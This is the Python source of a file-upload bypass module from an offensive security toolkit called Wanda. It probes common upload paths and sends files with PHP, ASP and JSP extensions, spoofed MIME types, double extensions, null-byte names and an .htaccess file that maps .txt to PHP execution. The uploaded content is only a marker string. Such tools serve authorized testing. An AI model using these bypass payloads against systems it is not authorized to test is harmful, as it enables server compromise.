# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_file_upload.py — NEW FILE. File upload bypass test.
import urllib.parse
import re
import os
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_file_upload",
    "category": "web",
    "description": "File upload bypass — extension, MIME, double extension tests",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "UPLOAD_FIELD": "file",
    "TEST_FILENAME": "wanda",
    "CONTENT": "WANDA_UPLOAD_CONTENT",
    "EXTENSIONS": "php,php5,phtml,php7,phar,aspx,asp,jsp,jspx",
}
REQUIRED = ["TARGET"]


def _multipart_body(field, filename, content, ctype):
    boundary = "----WandaBoundary" + str(int(time.time() * 1000))
    lines = []
    lines.append(f"--{boundary}")
    lines.append(f'Content-Disposition: form-data; name="{field}"; filename="{filename}"')
    lines.append(f"Content-Type: {ctype}")
    lines.append("")
    lines.append(content)
    lines.append(f"--{boundary}--")
    body = "\r\n".join(lines).encode()
    return body, f"multipart/form-data; boundary={boundary}"


def _detect_upload_endpoint(client, target, field):
    """Try to detect the upload endpoint by testing common paths."""
    paths = ["/upload", "/uploads", "/upload.php", "/file/upload", "/api/upload", "/api/files"]
    for p in paths:
        url = target.rstrip("/") + p
        body, ctype = _multipart_body(field, "test.txt", "hello", "text/plain")
        r = client.post(url, data=body, ctype=ctype)
        if r.ok and r.status in (200, 201, 202, 204):
            return url
    return target  # fall back to given target


def run(options, findings=None):
    target = options["TARGET"].strip()
    field = options.get("UPLOAD_FIELD", "file")
    base_name = options.get("TEST_FILENAME", "wanda")
    content = options.get("CONTENT", "WANDA_UPLOAD_CONTENT")
    extensions = [e.strip() for e in options.get("EXTENSIONS", "").split(",") if e.strip()]

    client = get_client(findings.workspace if findings else "default")
    module("FILE UPLOAD BYPASS")
    info(f"Target: {target}")

    # detect endpoint
    endpoint = _detect_upload_endpoint(client, target, field)
    info(f"Using endpoint: {endpoint}")

    divider()
    info("testing various bypass techniques")

    # Try each extension with various MIME types and filename tricks
    payloads = []
    for ext in extensions:
        # simple — try direct
        payloads.append((f"{base_name}.{ext}", f"image/{ext}"))
        # MIME - wrong type claim
        payloads.append((f"{base_name}.{ext}", "image/jpeg"))
        # double extension
        payloads.append((f"{base_name}.{ext}.jpg", "image/jpeg"))
        payloads.append((f"{base_name}.{ext}.png", "image/png"))
        # null byte (some servers)
        payloads.append((f"{base_name}.jpg%00.{ext}", "image/jpeg"))
        # .htaccess upload (for Apache)
    payloads.append((".htaccess", "text/plain"))
    # webshell-style filenames
    payloads.append((f"{base_name}.php.jpg", "image/jpeg"))
    payloads.append((f"{base_name}.jpg.php", "image/jpeg"))
    payloads.append((f"{base_name}.php.png", "image/png"))
    payloads.append((f"{base_name}.phtml", "application/x-httpd-php"))

    successful = []
    for fname, mime in payloads:
        if fname.startswith("."):
            content_use = content + "\nAddType application/x-httpd-php .txt\n"
        else:
            content_use = content
        body, ctype = _multipart_body(field, fname, content_use, mime)
        try:
            r = client.post(endpoint, data=body, ctype=ctype, timeout=15)
            if not r.ok:
                continue
            if r.status in (200, 201, 202, 204):
                # check response for file path or success
                if any(w in (r.body or "").lower() for w in ("upload", "success", "url", "/", "file")):
                    found(f"UPLOAD SUCCEEDED: {fname} (mime={mime})")
                    successful.append((fname, mime, r.body[:200]))
                    if findings:
                        findings.add_vuln({
                            "type": "file_upload",
                            "url": endpoint,
                            "detail": f"uploaded {fname} — status {r.status}",
                        }, severity="MEDIUM")
            elif r.status in (403, 400):
                info(f"  {fname}: blocked ({r.status})")
            else:
                info(f"  {fname}: status {r.status}")
        except Exception as e:
            warn(f"  {fname} error: {e}")
        time.sleep(0.2)

    divider()
    if successful:
        success(f"File upload — {len(successful)} file(s) uploaded")
        info("check where uploaded files go — try GET /uploads/<filename> or check response")
        if findings:
            for fname, mime, body in successful:
                findings.add_vuln({
                    "type": "file_upload_response",
                    "url": endpoint,
                    "detail": f"{fname} — response: {body[:150]}",
                }, severity="MEDIUM")
    else:
        info("File upload — no successful upload")
        info("note: check UPLOAD_FIELD=file — endpoint may use different field name")
